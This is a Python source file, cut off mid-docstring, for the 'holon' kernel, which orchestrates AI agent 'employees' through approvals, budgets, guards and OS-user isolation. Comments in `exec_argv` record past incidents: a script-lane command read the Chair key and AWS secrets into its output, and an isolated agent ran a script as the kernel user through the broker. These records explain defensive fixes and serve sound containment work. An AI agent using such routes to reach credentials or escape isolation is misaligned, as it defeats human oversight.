"""The kernel service: wires the organization, the work graph, memory, skills, briefs and drivers together.

Two ways for any harness to take part, neither requiring an integration:
  push  `holon dispatch`/`holon tick` claim a stage for an employee, write its brief, invoke its driver.
  pull  an employee session running anywhere calls `holon claim --as <emp>` (with its employee key),
        does the work, writes result.json, and calls `holon submit <run_id>` (with its run token).

The kernel's Python API trusts its caller's `actor`; the CLI authenticates who that is (security.py).
"""

from __future__ import annotations

import json
import os
import pwd
import re
import shlex
import shutil
import sqlite3
import subprocess
import time
import sys
import tomllib
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path

from holon.capabilities import decisions, kb as kb_mod, playbooks
from holon.capabilities.context import DEFAULT_BUDGET_CHARS, compile_context, identity_card
from holon.capabilities.decisions import Decider, choice, noul, p_yes, picked
from holon.capabilities import memory as mem
from holon.capabilities.memory import Memory
from holon.capabilities import skills as skills_mod
from holon.capabilities.skills import Library
from holon.core import contract, vocab
from holon.core.contract import EnvelopeError
from holon.bylaws import units
from holon.core import db
from holon.core.db import connect, migrate, now, write_txn, close as db_close
from holon.core.ids import new_id
from holon.core.paths import Home
from holon.core.vocab import CHAIR, EXECUTIVE, STAGES, BREAKER_BOUNDARIES


from holon.execution import autonomy, briefs, drivers, bylaws, grading, isolation, security, failure
from holon.execution import breaker
from holon.execution import lifecycle
from holon.execution.briefs import kernel_env
from holon.execution import policy as run_policy
from holon.execution.org import Org, approver_ref
from holon.execution.cron import Cron
from holon.execution.schedules import Schedules, unstaffed_stages, staffing_note
from holon.execution import staleness
from holon.execution.work import CHECKING, HELD, Claimant, Rules, TransitionError, Work

from holon.execution.kernel_lib import (
    CONFIG_KEYS,
    Claimed,
    DEFAULT_CONFIG,
    FAILURE_CAUSES,
    KernelRules,
    LANE_OPTIONS,
    METRIC_ZERO_IS_OFF,
    OBJECTIVE_PLAN,
    OBJECTIVE_REVIEW,
    SCRIPT_ALIVE_EVERY_S,
    SCRIPT_IGNORED_PATHS,
    SCRIPT_OUTPUT_CHARS,
    SCRIPT_WRITE_SCAN_DEPTH,
    SCRIPT_WRITE_SCAN_MAX,
    SkillExportError,
    _INTERPRETERS,
    _SEGMENT_SPLIT,
    _SHELL_KEYWORDS,
    _command_positions,
    _disk_refusals,
    _keep_both_ends,
    _kernel_owns,
    _metric_brief,
    _resolves_in,
    _since_days,
    _smoke_payload,
    _snapshot,
    _writes_between,
    command_resolves,
    config_owners,
    known_sections,
    load_config,
    operation_commands,
    unresolved_command_token,
    _GATE_STAGES,
)
from holon.execution.kernel_housekeeping import HousekeepingMixin
from holon.execution.kernel_dispatch import DispatchMixin

class Kernel(HousekeepingMixin, DispatchMixin):
    def __init__(self, home: Home, actor: str = CHAIR, readonly: bool = False,
                 allow_behind: bool = False):
        self.home = home
        self.actor = actor
        # AGENTS.md: "read live state only with mode=ro ... before you conclude." An audit,
        # a doctor run and a survey all reason about state that already exists, and every
        # one of them used to construct the write side of it: `connect` defaults to
        # read-write and `migrate` then runs DDL (`CREATE TABLE IF NOT EXISTS
        # schema_migrations`, an `ALTER TABLE ... ADD COLUMN checksum`, `UPDATE ... SET
        # checksum`) on every connection, so a probe that only reads leaves the db it
        # probed with a fresh `-wal` and its own migration stamps. `readonly=True` opens
        # `mode=ro` for both databases and skips migration: the kernel's read-only path
        # stays read-only. Writers (the heartbeat, a CLI command, the MCP server) take
        # the default, so no behaviour changes.
        self.readonly = readonly
        if not readonly:
            home.ensure()
        self.wconn = connect(home.work_db, readonly=readonly)
        self.mconn = connect(home.memory_db, readonly=readonly)
        # `if True` was here until 2026-11-04, and it was a lie: this docstring said
        # `readonly=True` "skips migration", the 2026-10-30 ledger row repeated it, and no
        # guard asserted it -- because the one guard that would have (a read-only kernel on an
        # instance with migrations pending) could not have passed against the live crash the
        # row was fixing. `db.migrate` then guarded itself, which made the call harmless
        # instead of fatal and turned the masked condition into a schema that was never
        # created: measured as `no such table: departments` in `org.bootstrap()` when a
        # read-only Kernel was constructed over an unmigrated db. A caller that forgets must
        # get a no-op (that is `db.migrate`'s guard), and a Kernel that KNOWS it is read-only
        # must not call it at all.
        # `allow_behind` IS FOR `holon migrate` AND NOTHING ELSE. MEASURED LIVE 2026-11-23: the
        # gate below raises on any writable open of a database with a pending migration, and
        # `cmd_migrate` receives an ALREADY-CONSTRUCTED Kernel -- so the one command whose entire
        # purpose is to resolve that state refused to run, telling the operator to run
        # `holon migrate`. Every command on the instance was dead until someone edited the database
        # by hand, and the message named a command that could not execute. No test caught it,
        # because the suite proves the REFUSAL and never runs the recovery.
        #
        # The caller that passes this is `cmd_migrate`, which snapshots first (unless `--yes`) and
        # then calls `db.migrate` itself. It is not a general escape hatch: it is not reachable from
        # the CLI except on that one verb, and the gate's whole point -- that opening a database
        # must never be a request to migrate -- is untouched for every other path.
        if not readonly and not allow_behind:
            # R7: a NEW database is initialised here; an ESTABLISHED one that is behind REFUSES.
            # This call was `migrate(...)`, so any writable process that opened an instance upgraded
            # it -- measured 2026-11-18, when 0032 rode in before its `vocab.py` update and broke
            # every kernel call for hours, with no snapshot to go back to. Opening the database was
            # the request; nothing had asked for the migration.
            db.init_or_check(self.wconn, "work")
            db.init_or_check(self.mconn, "memory")
        self.config = load_config(home)
        autonomy.policy(self.config)  # fail fast on a bad [autonomy] section
        self.work = Work(self.wconn, actor, KernelRules(self))
        # THE BREAKER IS LIVE ONLY WHEN THE CHAIR ARMED IT. `healing.breaker_enabled` defaults to
        # false, and the default holds: the heartbeat imports the working tree, so a gate nobody
        # tested must not start refusing claims on the next tick. With it off, `work.breaker` is
        # None and every gate call is a no-op -- which is exactly what the code read as before the
        # flag existed, so an instance that upgrades is unchanged until the Chair decides.
        if self.config.get("healing", {}).get("breaker_enabled") is True:
            from holon.execution import breaker as _breaker
            self.work.breaker = _breaker.Breaker(self.wconn)
        # The lifecycle table, read through one object so the flip has one writer (its docstring
        # says why). Constructed whether or not the breaker is armed: `lifecycle list` is a
        # read surface and must work on an instance that has never enabled healing.
        # GUARDED: an instance created before the table existed must still boot. A kernel that
        # refuses to start because a governance table is missing takes the whole estate down for
        # a feature nothing has enabled yet.
        from holon.execution import lifecycle as _lc
        try:
            self.lifecycle = _lc.Lifecycle(self.wconn)
        except Exception:
            self.lifecycle = None
        self.memory = Memory(self.mconn)
        # M-5/M-7: the memory budget and the review window are policy, so they are read here rather
        # than defaulted inside the capability. `0` means OFF, the file's convention for a ceiling
        # nobody has named; the slots carry real defaults because a budget of zero would be a
        # different product rather than an unset one.
        self.memory.review_window_days = int(self.config["memory"].get("review_days", mem.DEFAULT_REVIEW_DAYS) or 0)
        self.memory.steering_slots = int(self.config["memory"].get("steering_slots", mem.DEFAULT_STEERING_SLOTS) or 0)
        self.memory.novelty_slots = int(self.config["memory"].get("novelty_slots", mem.DEFAULT_NOVELTY_SLOTS) or 0)
        self.memory.steering_chars = int(self.config["memory"].get("steering_chars", mem.DEFAULT_STEERING_CHARS) or 0)
        # The dream pass (0009). Constructed here so the CLI and the loop reach it the same way, and
        # so it shares the memory connection -- the analyzer reads items through it and the organizer
        # writes through Memory, one writer.
        from holon.capabilities import dream as _dream

        self.dream = _dream.Dream(self.mconn, self.home)
        # G5: scoped rules are off unless armed. A mechanism that changes what every brief says is
        # deliberate, not an upgrade side effect.
        self.memory.rules_enabled = bool(self.config["memory"].get("rules_enabled", False))
        self.org = Org(self.wconn, actor, self.config, self.home)
        # An approved widening CHANGES THE TABLE, so it re-derives like every other writer:
        # the rows naming that approver were addressed to the ceiling it just moved.
        self.work.appliers["authority"] = lambda a: (
            self.org.write_authority(a["approver"], a["task_class"], a["max_grade"], a["reason"]),
            self.reroute_approvals(actor="kernel"))
        self.work.appliers["employee_status"] = self._apply_status
        self.work.appliers["operation"] = self._apply_operation
        # THE CIRCUIT MUST OUTLIVE THE PROCESS. Every tick/claim/run-script is a
        # short-lived CLI invocation, so an in-memory breaker forgot every 429 the
        # previous process had seen and each spawned agent hammered the failing lane.
        from holon.core.circuit import ProviderCircuit, RateLimitTracker
        self.decider = Decider(self.config["classifier"],
                               circuit=ProviderCircuit(path=self.home.runtime_dir / "circuit.sqlite3"),
                               rate_limits=RateLimitTracker(path=self.home.runtime_dir / "rate_limits.sqlite3"))
        self.work.run_terminated = self._release_run_budget
        self._build_cache: dict[str, str | None] = {}   # driver → harness build (H10), one probe per process
        self._budget_ledger = None
        self._validation_cache = None
        self._command_ledger = None
        self.skills = Library(home)
        self.schedules = Schedules(self.wconn, actor, self.home)
        # The audit trail's two acts. `holon audit walk` reads through `db.walk_chain` and this
        # capability carries the two writes a break calls for (G2.2/G2.3). Registered even in
        # read-only mode, and the read-only refusal lives in the capability's writer: a probe
        # asking for the method gets the kernel's refusal rather than an AttributeError.
        from holon.integrity.audit import Audit
        self.audit = Audit(self.wconn, actor, home, readonly=readonly)
        if not readonly:
            self.org.bootstrap()
        self.auth = security.Auth(self.wconn, home)

    @property
    def budget_ledger(self):
        if self._budget_ledger is None:
            from holon.execution.budget import BudgetLedger
            self._budget_ledger = BudgetLedger(self.home.runtime_dir / "budgets.sqlite3")
        return self._budget_ledger

    @property
    def validation_cache(self):
        if self._validation_cache is None:
            self._validation_cache = staleness.ValidationCache(
                self.home.runtime_dir / "validation_cache.sqlite3"
            )
        return self._validation_cache

    @property
    def command_ledger(self):
        if self._command_ledger is None:
            from holon.execution.command_ledger import CommandLedger
            self._command_ledger = CommandLedger(self.home.runtime_dir / "commands.sqlite3")
        return self._command_ledger

    def _effective_grade_for_promotion(self, work: dict) -> str:
        """The grade this work was APPROVED at, as a `G<n>` label for `is_critical_change`.

        The plan stage's `grade` is the effective grade the kernel computed and the approver acted
        on (`max(floor, proposed)`), so it is the number the promotion's criticality test must
        see. An unplanned work (no approved plan, as with the fast lane) reads G0: with no planner
        proposed a grade and no plan to audit, the path heuristics in `is_critical_change` decide.
        """
        plan = self.work.approved_plan(work["id"])
        grade = plan.get("grade") if plan else None
        return f"G{grade}" if isinstance(grade, int) else "G0"

    def _release_path_claims(self, run_id: str) -> None:
        """Drop this run's path claims; the run still ends, so a failure only reports."""
        try:
            from holon.execution import workspace
            workspace.PathClaimRegistry(self.home.runtime_dir / "claims.sqlite3").release_owner(run_id)
        except Exception as e:      # the run still ended; the leak is reported, not hidden
            try:
                with write_txn(self.wconn):
                    self.work._event("run", run_id, None, None,
                                     f"path-claim release failed: {type(e).__name__}: {e}")
            except Exception:
                pass

    def _release_run_budget(self, run_id: str) -> None:
        """An abnormal run end drops its reservation AND its path claims.

        `release_owner` used to run only on the happy submit path, so an agent that was
        killed or timed out held its file claims for the full 3600 s lease and starved
        parallel workers that wanted the same paths. The terminal transition is the one
        event every abnormal end passes through, so both releases are bound there.
        """
        if not self.readonly:
            self.budget_ledger.release(run_id)
        self._release_path_claims(run_id)

    def _reconcile_budget_orphans(self) -> list[str]:
        """Release reservations whose run is already terminal.

        The release hook covers every transition that goes through `Work._close_run`,
        but a process killed between `reserve` and `_close_run` leaves a pending row
        whose run has stopped. Reconciling here means one crashed claim can no longer
        lock its department out of every future claim.
        """
        if self.readonly:
            return []
        released: list[str] = []
        for run_id in self.budget_ledger.pending_run_ids():
            row = self.wconn.execute("SELECT status FROM runs WHERE id=?", (run_id,)).fetchone()
            if row is None or row["status"] != "running":
                self.budget_ledger.release(run_id)
                released.append(run_id)
        return released

    def _cumulative_budget(self, slug: str | None):
        if not slug:
            return None, None
        cap = self.budget(slug)
        max_tok = int(cap.get("max_tokens_per_dept_per_day") or 0)
        max_usd = float(cap.get("max_usd_per_dept_per_day") or 0.0)
        if max_tok <= 0 and max_usd <= 0.0:
            return None, None
        from holon.execution.budget import BudgetLiability, BudgetPolicy
        res_tok = int(cap.get("reservation_tokens_per_run") or cap.get("tokens_per_run") or 0)
        res_usd = float(cap.get("reservation_usd_per_run") or cap.get("cost_per_run") or 0.0)
        pol = BudgetPolicy(
            max_tokens=max_tok if max_tok > 0 else None,
            max_usd=max_usd if max_usd > 0.0 else None,
        )
        allowance = BudgetLiability(
            tokens=res_tok if max_tok > 0 and res_tok > 0 else None,
            usd=res_usd if max_usd > 0.0 and res_usd > 0.0 else None,
            cost_state="known" if ((max_tok <= 0 or res_tok > 0) and (max_usd <= 0.0 or res_usd > 0.0)) else "unknown",
        )
        return pol, allowance

    def close(self) -> None:
        # through db.close, not conn.close: a read-only connection's record is dropped with the
        # object, so a later connection handed the same id cannot look read-only to a write path
        db_close(self.wconn)
        db_close(self.mconn)

    # ── helpers ───────────────────────────────────────────────────────────
    @property
    def isolation(self) -> dict | None:
        """{"agent_user", "broker", "runner"} when agents run as their own user, else None."""
        c = self.config["isolation"]
        iid = self.auth.instance_id
        # The account the root script records when it creates the agent user. The activation's
        # one manual step (measured 2026-10-26) was copying the `[isolation]` block into
        # holon.toml by hand: the script runs as root, the config is this user's file, so it
        # could only `echo` the block. The Chair ruled the step automatable, so the script now
        # writes the name it creates into `$HOLON_HOME/isolation/agent-user` (chowned here) and
        # this accessor adopts it when the config is silent. The config always wins — an
        # operator who wrote a name keeps it — and a record naming no account on this host is
        # refused, because fencing a user that does not exist would break every dispatch.
        agent_user = c["agent_user"]
        if not agent_user:
            record = self.home.root / "isolation" / "agent-user"
            try:
                named = record.read_text().strip()
            except OSError:
                named = ""
            if named:
                try:
                    pwd.getpwnam(named)
                except KeyError:
                    return None
                agent_user = named
        if not agent_user:
            return None
        # The ADDRESS the runner serves is the one the root script recorded, when the config is
        # silent -- the same rule as the account, and for the same reason: the unit reads this
        # address AT START (one `holon-runner.service`, re-pointed rather than duplicated), so
        # the address the kernel asks for and the address the runner serves are the same fact
        # from one place. The config always wins.
        runner = c["runner"]
        if not runner:
            try:
                runner = (self.home.root / "isolation" / "runner-address").read_text().strip()
            except OSError:
                runner = ""
        return {"agent_user": agent_user, "broker": c["broker"] or f"@holon-broker-{iid}",
                "runner": runner or f"@holon-runner-{iid}"}

    def exec_argv(self, argv: list[str], *, cwd: str, env: dict | None = None,
                  timeout_s: float = 300.0) -> tuple[int, str]:
        """Run an argv the kernel resolved itself, fenced the same way the script lane is.

        WHY THIS EXISTS SEPARATELY FROM `_exec`
        --------------------------------------
        `_exec` takes a command STRING and hands it to `drivers.execute`, which is right for a
        script-lane command an operator typed. A caller that already resolved a path to a real
        file (a declared department entry point) must NOT re-render it into a shell string: the
        path is data, and quoting it back into a command line is where an injection would live.

        What it inherits from `_exec`, and why it matters:
          * `_check_env()` -- the ALLOWLIST. Measured 2026-11-12: a script-lane command saw
            HOLON_CHAIR_KEY_FILE, AWS_SECRET_ACCESS_KEY and a provider key, read the Chair key,
            and a fragment landed IN THE WORK'S OUTPUT. `dept run` originally passed
            `dict(os.environ)`, which reintroduced exactly that.
          * `isolation.run` -- as the AGENT user when isolation is on. `dept run` originally
            called `subprocess.run` directly, so an isolated agent reaching it through the
            broker got a script running as the KERNEL user, defeating BYLAWS §11. It is actor
            `employee` and therefore in `agent_commands()`: measured 2026-11-16, one of 76
            commands an isolated agent may call.
        """
        import subprocess
        environ = {**self._check_env(), **(env or {})}
        iso = self.isolation
        if iso:
            code, out, err = isolation.run(iso["runner"], argv, cwd, environ, timeout_s)
            return code, out + err
        try:
            proc = subprocess.run(argv, cwd=cwd, env=environ, timeout=timeout_s,
                                  capture_output=True, text=True)
        except subprocess.TimeoutExpired:
            return 124, "timed out"
        return proc.returncode, (proc.stdout or "") + (proc.stderr or "")

    def _exec(self, cmd: str, cwd: str, env: dict, timeout_s: float, alive=None,
              alive_every_s: float | None = None) -> tuple[int, str]:
        iso = self.isolation
        poll = {"alive_every_s": alive_every_s} if alive_every_s is not None else {}
        if iso:
            # the same safe base the non-isolated branch gets: `_check_env` strips the Chair,
            # employee and run credentials and adds HOLON_HOME — and carries PATH, without which
            # a spawn sees only the shell's built-in default (measured live 2026-10-26:
            # /usr/local/sbin:/usr/local/bin:/usr/bin, omitting ~/.local/bin where every granted
            # harness lives, so a bare `sourcehound` failed with 127 though the binary was
            # granted; the caller's env still overrides any name). The runner adds nothing.
            code, out, err = isolation.run(iso["runner"], cmd, cwd, {**self._check_env(), **env}, timeout_s,
                                           alive=alive, **poll)
        else:
            code, out, err = drivers.execute(cmd, cwd, {**self._check_env(), **env}, timeout_s,
                                             alive=alive, **poll)
        return code, out + err

    def _dept_scope(self, dept_id: str | None) -> str | None:
        return f"dept:{self.org.dept(dept_id)['slug']}" if dept_id else None

    def _dept_slug(self, dept_id: str | None) -> str | None:
        return self.org.dept(dept_id)["slug"] if dept_id else None

    def claimant(self, employee_id: str | None) -> tuple[Claimant, dict | None]:
        if not employee_id:
            return Claimant(), None
        e = self.org.employee(employee_id)
        if e["status"] not in ("active", "probation"):
            raise TransitionError(f"employee {employee_id} is {e['status']}")
        # NO `org.ceo()` LOOKUP HERE. It fed `Claimant.is_ceo`, which nothing read, so every claim
        # in the instance paid for a query whose answer was discarded. `in_executive` is the field
        # the claim's SQL reads, and it comes from the employee row already in hand.
        return Claimant(id=e["id"], dept_id=e["dept_id"], stages=tuple(e["stages"]),
                        in_executive=e["dept"] == EXECUTIVE,
                        task_classes=tuple(e["task_classes"]) if e.get("task_classes") else None), e

    def identity(self, employee_id: str) -> str:
        e = self.org.employee(employee_id)
        mgr = self.org.employee(e["reports_to"]) if e.get("reports_to") else None
        auth = [r for r in self.org.authority_table() if r["approver"] == approver_ref(e["id"])]
        return identity_card(e, mgr, auth, self.org.review(e["id"]), self.org.predecessors(e["id"]))

    # ── decisions (the Chair's gate, and any delegated approver's) ────────
    def decide(self, ref: str, decision: str, note: str | None = None, recurring: bool = False,
               review_run: str | None = None) -> dict:
        out = self.work.decide(ref, decision, note, recurring, review_run)
        work, approval = out["work"], out["approval"]
        if out["operations"]:
            author = (self.work.output(out["plan"]["id"]) or {"body": {}})["body"].get("author")
            out["operations"] = self._operations_from_items(out["operations"], out["decider"],
                                                        f"emp:{author}" if author else out["decider"])
        author = (self.work.output(out["plan"]["id"]) or {"body": {}})["body"].get("author")
        self.memory.record_review(work, author, decision + "d", note, self._dept_scope(work["dept_id"]))
        if decision == "approve" and out["decider"] != CHAIR and out["decider"] == approval["approver"] \
                and self.org.should_sample(approval["id"], work["dept_id"]):
            with write_txn(self.wconn):
                self.wconn.execute("INSERT OR IGNORE INTO audit_samples (task_id, approver, sampled_at) VALUES (?,?,?)",
                                   (approval["id"], out["decider"], now()))
            out["audit_sampled"] = True
        return out

    def approve(self, ref: str, note: str | None = None, recurring: bool = False, review_run: str | None = None):
        return self.decide(ref, "approve", note, recurring, review_run)

    def reject(self, ref: str, note: str, review_run: str | None = None) -> dict:
        return self.decide(ref, "reject", note, review_run=review_run)

    def regrade(self, ref: str, grade: int, note: str) -> dict:
        if self.actor != CHAIR:
            raise TransitionError("only the Chair regrades plans")
        approval = self.work.resolve_approval(ref)
        work = self.work.get(approval["parent_id"])
        author = self.work.plan_for_approval(approval["id"])["output"]["body"].get("author")
        approver = self.org.resolve_approver(work, grade, author)
        return self.work.set_grade(approval["id"], grade, approver, note)

    def answer(self, ref: str, text: str) -> dict:
        work = self.work.work_of(ref)
        question = work.get("blocked_reason") or "planner question"
        work = self.work.answer(ref, text)
        scope = work.get("project_ref") or self._dept_scope(work["dept_id"]) or "org"
        self.memory.add_item(scope, "decision", f"Q: {question}\nA: {text}", self.actor, confidence="high")
        return work

    def verify(self, ref: str, verdict: str, note: str, run_id: str | None = None) -> dict:
        out = self.work.verify(ref, verdict, note, run_id)
        if out["work"]["status"] == "done":
            out["skill_changes"] = self.apply_skill_changes(out["work"])
            self._register_guard(out["work"])
        plan = self.work.approved_plan(out["work"]["id"])
        change = None
        decider = plan["approval"]["decided_by"] if plan else None
        if decider and decider.startswith("emp:"):
            change = self._earned_authority(decider, out["work"].get("task_class"))
        return {**out, "authority_change": change}

    def _register_guard(self, work: dict) -> None:
        """K-2: an incident's verified fix may register one guard — the fixer's `guard` field names a
        [checks.class] entry (the Chair authored the command; the fixer only names it, because the
        heartbeat runs guards as its own user). The heartbeat runs it forever; a failure reopens the
        incident. A fix that registers nothing is a doctor warning until waived."""
        if work.get("task_class") != "incident":
            return
        ex = self.work.latest(work["id"], "execute")
        body = (self.work.output(ex["id"]) or {}).get("body") or {} if ex else {}
        g = body.get("guard")
        if not isinstance(g, dict) or not g.get("check"):
            return
        name = (g.get("name") or work["title"][:60]).strip()
        with write_txn(self.wconn):
            self.wconn.execute("INSERT OR REPLACE INTO guards VALUES (?,?,?,?,?)",
                               (work["id"], name, g["check"], int(g.get("timeout") or 60), now()))
            self.work._event("work", work["id"], None, None, f"guard registered: {name} ({g['check']})")

    def _write_reach_manifest(self) -> None:
        """Write the roots the AGENT is owed read access to, where the agent can read them.

        WHY A FILE AND NOT A DERIVATION IN THE PROBE. A `[checks.class]` command runs through the
        runner -- as the AGENT, with `HOLON_HOME` set (measured 2026-11-24: `id -un` inside `_exec`
        returns the agent user). The agent cannot read the kernel's database, and must not: law 3
        gives the kernel sole write and every other capability read-only. So a probe that derived
        its own root list would need the one file the boundary exists to withhold.

        MEASURED: `[isolation] reads` declares 17 roots while `isolation.reach(k)` derives **86** --
        it adds the distribution tree, the scope roots, each pooled unit's directory and the
        runner's own address. A probe reading the config checked 17 of 86, so a `permission`-class
        gate opened on a derived root could never re-arm: the check it re-arms on could not see the
        fault. The kernel writes the list; the probe reads it.

        Written on the class-check path because that is the kernel-side moment that already runs
        every heartbeat and already has the connection. Best-effort: a home that cannot take the
        write leaves the probe on its declared-list fallback rather than failing the check.
        """
        try:
            from holon.execution import isolation
            roots = sorted(str(r) for r in isolation.reach(self).get("reads") or [])
            if not roots:
                return
            path = self.home.root / "isolation" / "read-roots"
            body = "\n".join(roots) + "\n"
            # WRITE ONLY WHEN IT CHANGED. This runs every heartbeat; an unconditional rewrite is a
            # 5 KB file replaced every two minutes for a list that moves when the org does.
            try:
                if path.read_text() == body:
                    return
            except OSError:
                pass
            path.parent.mkdir(parents=True, exist_ok=True)
            tmp = path.with_suffix(".tmp")
            tmp.write_text(body)
            tmp.replace(path)
        except Exception:
            return

    def _class_check_triggers(self) -> list[dict]:
        """Run every `[breaker] class_checks` check the heartbeat is bound to.

        THE THIRD LOCK. `doctor breaker.unreleasable` names two reasons a gate cannot re-arm --
        `[breaker] class_checks` UNSET so `check_id` is NULL, and an empty `guards` table so nothing
        runs the check that did resolve. There is a third, structural: `enter_probing` has exactly
        one caller (`_rearm_gated`), and `_rearm_gated` is reached from exactly one place -- the
        `guards` loop below. A gate opened by a RUN failure never has a guards row, because
        `_register_guard` writes only from an INCIDENT's verified execute output carrying a `guard`
        field, and a run failure is not an incident with a fix. So the binding resolves, the gate
        records the name, and nothing ever runs it. Measured live 2026-11-24: a gate carrying
        `check_id` with 0 guards rows made `_guard_triggers()` return `[]`.

        The binding IS the statement that this check is the repair for this class, so it needs no
        incident, no fixer and no guards row to say so. This runs it.

        A FAILING class check deliberately does NOT open an incident per gate: it is estate-wide, so
        a broken boundary is ONE defect, not one per gated subject -- and the doctor's
        `breaker.unreleasable` row already carries the estate-wide fact.
        """
        self._write_reach_manifest()
        bound = (self.config.get("breaker", {}) or {}).get("class_checks", {}) or {}
        classes = (self.config.get("checks", {}) or {}).get("class", {}) or {}
        if not bound:
            return []
        out: list[dict] = []
        for failure_class, name in sorted(bound.items()):
            spec = classes.get(name)
            if not spec:
                # A name nothing runs. Reported once, as a doctor finding would be, rather than
                # silently skipped: this is the exact state the binding exists to prevent.
                out.append({"class_check": name, "failure_class": failure_class,
                            "error": f"[checks.class.{name}] does not exist: the binding is dead"})
                continue
            cmds = spec.get("commands") or []
            code, tail = 0, ""
            for cmd in cmds:
                c, t = self._exec(cmd, str(self.home.root), {}, float(spec.get("timeout") or 60))
                code, tail = (code or c), (tail or t)
            if not code:
                # A PASSING CLASS CHECK IS A REPAIR: every gate bound to it is re-armed.
                #
                # Directly, not through `_rearm_gated`: that method opens with
                # `if self.work.breaker is None: return`, and the gate TABLE is not the kernel's
                # Breaker object -- a gate can exist and be gated while `work.breaker` is None, so
                # delegating here re-armed nothing and returned success. Measured 2026-11-24: the
                # gate sat at `gated` with `check_id='reach'` and a passing bound check, and
                # `_rearm_gated` exited on the None before looking anything up.
                #
                # The gate's own statement of what must be repaired still binds, so the row's
                # `check_id` is matched rather than assumed: a class check clears only the gates
                # that name it.
                from holon.execution import breaker as _bk
                br = self.work.breaker or _bk.Breaker(self.wconn)
                for g in self.wconn.execute(
                        "SELECT subject_key, stage FROM automation_gates "
                        "WHERE check_id=? AND state='gated'", (name,)).fetchall():
                    br.enter_probing(g["subject_key"], g["stage"], check_passed=True, check=name)
                continue
            out.append({"class_check": name, "failure_class": failure_class,
                        "error": f"[checks.class.{name}] exited {code}: {tail.strip()[-300:]}"})
        return out

    def _guard_triggers(self) -> list[dict]:
        """K-2: registered guards run on the heartbeat like smoke checks; a failing one reopens its
        incident — a fixed defect is re-checked forever, not just remembered. A guard names a
        [checks.class] entry: the heartbeat runs the Chair's command in the fix's workdir, never
        shell an employee wrote."""
        out = []
        out.extend(self._class_check_triggers())
        for g in self.wconn.execute("SELECT * FROM guards").fetchall():
            cmds = ((self.config.get("checks") or {}).get("class") or {}).get(g["check"], {}).get("commands", [])
            w = self.work.get(g["work_id"])
            cwd = w.get("workdir") if w and w.get("workdir") and Path(w["workdir"]).is_dir() else str(self.home.root)
            code, tail = (0, "")
            if not cmds:
                code, tail = 1, f"[checks.class.{g['check']}] no longer exists: the guard is dead — " \
                                "reregister it or waive the incident"
            for cmd in cmds:
                c, t = self._exec(cmd, cwd, {}, g["timeout"] or 60)
                code, tail = (code or c, tail or t)
            if not code:
                # A PASSING GUARD IS A REPAIR, not merely an absence of news. The gate that named
                # this check is waiting for exactly this, and without the call it waited forever --
                # which is the same as having no gate, only quieter.
                self._rearm_gated(g["work_id"], g["check"])
                continue
            if code:
                r = self._incident(f"Incident: guard '{g['name']}' failed",
                                   f"The guard registered by the fix of {g['work_id']} "
                                   f"([checks.class.{g['check']}], run in {cwd}) exited {code}:\n```\n"
                                   f"{tail.strip()[-400:]}\n```\n"
                                   "This defect was fixed and verified once; it is back. Find what regressed, "
                                   "fix it, and the guard passing again closes this.")
                if r:
                    out.append(r)
        return out

    def _invariant_triggers(self) -> list[dict]:
        """U3 (bound invariants, 2026-11-14): a decision that names a [checks.class] runs on the
        heartbeat like a guard. A guard is registered by an incident's fix; an invariant is registered
        by the record that states it — so a lesson the organization wrote down is enforced from the
        moment it is written, not from the next incident. This is the same loop as _guard_triggers
        with a second source; a violation mints an incident whose title names the record, and the
        guard stays registered until the record is retired."""
        import re as _re
        from holon.integrity.lint import DIST as _dist_path
        out = []
        d = _dist_path / "docs" / "decisions"
        if not d.is_dir():
            return out
        for f in sorted(d.glob("AD-*.md")):
            head = f.read_text(errors="replace")[:2000]
            if not head.startswith("---"):
                continue
            fm = head.split("---", 2)[1]
            def _key(name):
                m = _re.search(rf"^{name}:\s*(.*)$", fm, _re.M)
                return (m.group(1).strip().strip('"').strip("'") if m else "")
            if _key("status") != "active":
                continue
            binding, subject = _key("binding"), _key("subject")
            if not binding or binding.startswith("test:"):
                continue          # a suite test is the release gate, not the heartbeat's
            cmds = ((self.config.get("checks") or {}).get("class") or {}).get(binding, {}).get("commands", [])
            if not cmds:
                # A binding whose class is gone is a corpus defect, not a runtime incident: the doctor's
                # ad.dead_binding reports it, and minting an incident per record per tick would make the
                # incident stream the noise the binding exists to remove.
                continue
            code, tail = 0, ""
            for cmd in cmds:
                c, tt = self._exec(cmd, str(self.home.root), {}, 120)
                code, tail = (code or c, tt or tail)
            # The other half of the loop: an invariant that holds again closes the incident its
            # violation opened, the same way the doctor's sweep closes a check that reads clean. Without
            # this the incident waits for a body to investigate a cause that is already gone, and the
            # queue fills with incidents nobody can fix.
            if not code:
                for t_ in self.wconn.execute(
                        "SELECT id FROM tasks WHERE task_class='incident' AND status='open' AND title=?",
                        (f"Incident: invariant {f.stem[:6]} violated",)).fetchall():
                    self.work._finish(self.work.get(t_[0]), "done",
                                      "the bound invariant holds again (the check reads clean)", actor="kernel")
                continue
            if code:
                r = self._incident(f"Incident: invariant {f.stem[:6]} violated",
                                   f"The decision {f.name} ({subject}) is violated: [checks.class.{binding}] "
                                   f"exited {code} in {self.home.root}:\n```\n{tail.strip()[-400:]}\n```\n"
                                   f"Restore the invariant, and the check passing again closes this.")
                if r:
                    out.append(r)
        return out

    # ── authority: narrowing applies at once, widening needs the approver the autonomy policy names ──
    def _approver_dept(self, approver: str) -> str | None:
        return self.org.employee(approver[4:])["dept"] if approver.startswith("emp:") else None

    def _earned_authority(self, approver: str, task_class: str | None) -> dict | None:
        pol = self.org.policy(self._approver_dept(approver))
        change = self.org.earned_authority_change(approver, task_class, pol["promote_after"], pol["auto_promote_cap"])
        if change:
            change.update(self.set_authority(change["approver"], change["task_class"], change["to"], change["reason"],
                                             requested_by="kernel"))
            # `set_authority` re-derives, so a demotion moves the rows it invalidated without a
            # second call here. MEASURED LIVE 2026-11-24 (the reason this is not left to the
            # caller): an audit `disagree` demoted the CEO on `improvement` from G3 to G2 and the
            # 108 grade-3 `improvement` approvals still named her with a ceiling of 2, so no one
            # could give the signature those rows waited for and nothing reported it.
        return change

    def _reroute_ready(self, rows: list, actor: str, why: str) -> list[dict]:
        """Re-derive the approver for the READY rows in `rows` from the CURRENT authority table.

        ONE reader, because there is one rule: `approver` is a snapshot written at mint by
        `resolve_approver`, and the authority table moves underneath it. A grant needs the rows
        that should now be theirs; a demotion needs the rows that must leave theirs. Both are the
        same question asked over a different row set, so both come through here -- the alternative
        is two copies of the author-lookup / resolve / event / write sequence, and the second copy
        is the one that drifts (measured in this file's own history: the grant half landed and the
        demotion half did not exist).

